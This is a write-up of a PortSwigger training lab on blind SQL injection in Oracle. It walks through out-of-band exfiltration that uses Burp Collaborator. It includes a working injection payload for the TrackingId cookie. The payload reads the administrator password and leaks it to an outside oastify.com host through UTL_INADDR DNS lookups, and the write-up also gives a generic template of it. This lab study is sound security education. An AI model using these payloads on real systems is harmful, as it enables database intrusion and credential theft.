## Lab Goal

Exploit a **Blind SQL Injection** vulnerability to extract the **administrator** password using **Burp Collaborator (OAST)**, then log in as the administrator.

---

# Vulnerability

The application uses a **TrackingId** cookie for analytics.

Example:

```http
Cookie: TrackingId=xxxxxxxx
```

The cookie value is concatenated into a backend SQL query.

The application:

- Does not display SQL errors.
- Does not return query results.
- Does not have observable timing differences.

The SQL query is executed **asynchronously**, so the only way to retrieve data is through **Out-of-Band (OAST) data exfiltration**.

---

# Target

Database:

```
users
```

Columns:

```
username

password
```

Goal:

```
Retrieve administrator password.
```

---

# Initial Observation

Testing normal SQL Injection techniques:

- UNION SQL Injection
- Error-Based SQL Injection
- Time-Based SQL Injection

All returned the same response with no timing differences.

This indicates that the application is completely blind and asynchronous.

---

# Burp Collaborator

Open:

```
Burp → Burp Collaborator
```

Click:

```
Copy to clipboard
```

Example domain:

```text
0xymnl4wfvzn10tnszbmwcwwcnie65uu.oastify.com
```

---

# Exploitation

Instead of sending only a DNS lookup, concatenate the administrator password with the Collaborator domain.

Payload:

```sql
'||(
SELECT UTL_INADDR.GET_HOST_ADDRESS(
(
SELECT password
FROM users
WHERE username='administrator'
)
||'.0xymnl4wfvzn10tnszbmwcwwcnie65uu.oastify.com'
)
FROM dual
)||'
```

---

# Why It Works

First, Oracle executes:

```sql
SELECT password
FROM users
WHERE username='administrator'
```

Example result:

```text
pex4vaz8gq8hl4vcidqb
```

Then Oracle concatenates:

```text
pex4vaz8gq8hl4vcidqb
+
.0xymnl4wfvzn10tnszbmwcwwcnie65uu.oastify.com
```

Resulting hostname:

```text
pex4vaz8gq8hl4vcidqb.0xymnl4wfvzn10tnszbmwcwwcnie65uu.oastify.com
```

Oracle performs a DNS lookup for this hostname.

---

# Verify the Interaction

Return to Burp Collaborator.

Click:

```
Poll now
```

Collaborator receives:

```text
DNS Lookup

pex4vaz8gq8hl4vcidqb.0xymnl4wfvzn10tnszbmwcwwcnie65uu.oastify.com
```

The first subdomain:

```text
pex4vaz8gq8hl4vcidqb
```

is the leaked administrator password.

Use it to log in as:

```
administrator
```

and solve the lab.

---

# Attack Workflow

```text
Find SQL Injection
        |
        v
No Errors
No Output
No Timing Differences
        |
        v
Use Burp Collaborator
        |
        v
Generate Collaborator Domain
        |
        v
Read administrator password
        |
        v
Append password to Collaborator domain
        |
        v
Oracle performs DNS lookup
        |
        v
Collaborator captures hostname
        |
        v
Extract password
        |
        v
Login as administrator
```

---

# Oracle Functions Used

Resolve hostname:

```sql
UTL_INADDR.GET_HOST_ADDRESS()
```

String concatenation:

```sql
||
```

Oracle dummy table:

```sql
dual
```

---

# Burp Tools Used

- Burp Repeater
- Burp Collaborator

---

# Bug Bounty Notes

Out-of-Band Data Exfiltration is useful when:

- SQL query results are hidden.
- SQL errors are suppressed.
- No timing differences exist.
- The application executes queries asynchronously.

Instead of confirming SQL execution only, OAST can leak:

- Usernames
- Passwords
- API Keys
- Secrets
- Database version

through DNS or HTTP requests.

---

# Payload Used

```sql
'||(
SELECT UTL_INADDR.GET_HOST_ADDRESS(
(
SELECT password
FROM users
WHERE username='administrator'
)
||'.YOUR-COLLABORATOR-ID.oastify.com'
)
FROM dual
)||'
```

---

# Key Learning Points

- OAST can exfiltrate sensitive data without any visible application response.
- Oracle networking functions can be abused to send attacker-controlled DNS requests.
- Burp Collaborator captures outbound interactions from the database server.
- The leaked data appears as part of the queried hostname.

---

# Difference Between OAST Labs

## Out-of-Band Interaction

Goal:

```
Trigger a DNS lookup only.
```

Example:

```sql
UTL_INADDR.GET_HOST_ADDRESS(
'YOUR-COLLABORATOR-ID.oastify.com'
)
```

---

## Out-of-Band Data Exfiltration

Goal:

```
Leak sensitive data through the DNS request.
```

Example:

```sql
UTL_INADDR.GET_HOST_ADDRESS(
password || '.YOUR-COLLABORATOR-ID.oastify.com'
)
```

---

# PortSwigger Lab

**Category:** Blind SQL Injection

**Technique:** Out-of-Band (OAST) Data Exfiltration

**Database:** Oracle

**Injection Point:** TrackingId Cookie

**Lab:** Blind SQL injection with out-of-band data exfiltration